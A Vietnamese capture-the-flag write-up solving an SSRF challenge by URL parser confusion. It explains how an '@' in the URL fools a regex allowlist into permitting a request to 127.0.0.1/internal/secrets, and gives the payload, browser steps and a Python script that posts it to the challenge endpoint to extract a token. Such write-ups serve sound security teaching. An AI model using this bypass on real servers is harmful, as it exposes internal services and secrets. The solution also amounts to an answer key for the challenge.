Đây là một bài CTF rất thực tế về lỗ hổng **SSRF (Server-Side Request Forgery)** kết hợp với kỹ thuật **URL Parser Confusion (Nhầm lẫn trình phân tích URL)**. 

### Phân tích lỗ hổng:
Hệ thống có 2 thành phần hoạt động không đồng nhất:
1. **Validator (Bộ kiểm tra hợp lệ):** Dùng một biểu thức chính quy (Regex) tự viết rất ngây ngô. Khi gặp một URL có chứa ký tự `@` (dùng để xác thực user:password), nó lại hiểu lầm phần **trước** dấu `@` là tên miền (Host).
2. **Fetcher (Bộ phận thực thi gọi URL):** Dùng thư viện chuẩn của hệ thống để gọi HTTP. Theo chuẩn RFC 3986, thư viện này hiểu đúng rằng phần **trước** `@` chỉ là thông tin đăng nhập (userinfo), còn phần **sau** `@` mới là địa chỉ IP/Tên miền thực sự cần kết nối tới.

**Mục tiêu của chúng ta:**
* Đánh lừa **Validator** tin rằng chúng ta đang gọi đến tên miền hợp lệ (ví dụ: `supplier-a.example`).
* Ép **Fetcher** gọi đến địa chỉ nội bộ chứa bí mật: `127.0.0.1/internal/secrets`.

👉 **Cách kết hợp hoàn hảo (Payload):**
`http://supplier-a.example@127.0.0.1/internal/secrets`

Khi bạn gửi URL này lên:
* **Validator** cắt từ đầu đến dấu `@` và thấy `supplier-a.example` nằm trong danh sách trắng (Allowlist) -> Cho qua!
* **Fetcher** phân tích đúng chuẩn, xem `supplier-a.example` là username đăng nhập, và thực hiện kết nối tới host thực sự là `127.0.0.1` với đường dẫn `/internal/secrets` -> Trúng đích!

---

### Cách giải quyết (Làm trực tiếp trên Web)

Rất đơn giản, bạn chỉ cần thao tác trên giao diện như sau:

1. Copy đoạn URL sau:
   ```text
   http://supplier-a.example@127.0.0.1/internal/secrets
   ```
2. Dán vào ô **Target URL** trên giao diện Web.
3. Bấm nút **POST /fetch**.
4. Nhìn xuống bảng **Response**, nếu thành công, bạn sẽ thấy thông báo trả về chứa `audit_token`. Trang web cũng sẽ tự động điền Token này vào ô Proof Code cho bạn.
5. Cuối cùng, bấm nút **Claim flag** để nhận Cờ.

---

### Hoặc giải bằng Script Python (Tự động hóa)

Nếu bạn muốn dùng code để lưu lại làm tài liệu, hãy chạy đoạn Python sau (Nhớ thay `seed` bằng seed mới nhất của bạn trên web nhé):

```python
import requests
import json

# Thay seed của bạn vào đây
seed = "2ff615f6811e51755ea7931b0e2bbc0d91dda84437632d954094fbad5a6a696c"
url = f"https://hackforachangeruntime.vercel.app/api/aid-agency-mirror?seed={seed}&action=fetch"

# Payload SSRF khai thác sự nhầm lẫn của URL Parser
payload_url = "http://supplier-a.example@127.0.0.1/internal/secrets"

print("[*] Đang gửi payload SSRF để vượt rào (Bypass Allowlist)...")
response = requests.post(url, json={"url": payload_url})
data = response.json()

print(f"[*] Phản hồi từ Server:\n{json.dumps(data, indent=2)}")

if 'response_body' in data and 'audit_token' in data['response_body']:
    token = data['response_body']['audit_token']
    print(f"\n[+] 🎉 THÀNH CÔNG! Đã lấy được bí mật từ mạng nội bộ.")
    print(f"✅ MÃ PROOF CODE CỦA BẠN LÀ: {token}")
else:
    print("\n[-] Thất bại, hãy kiểm tra lại URL payload.")
```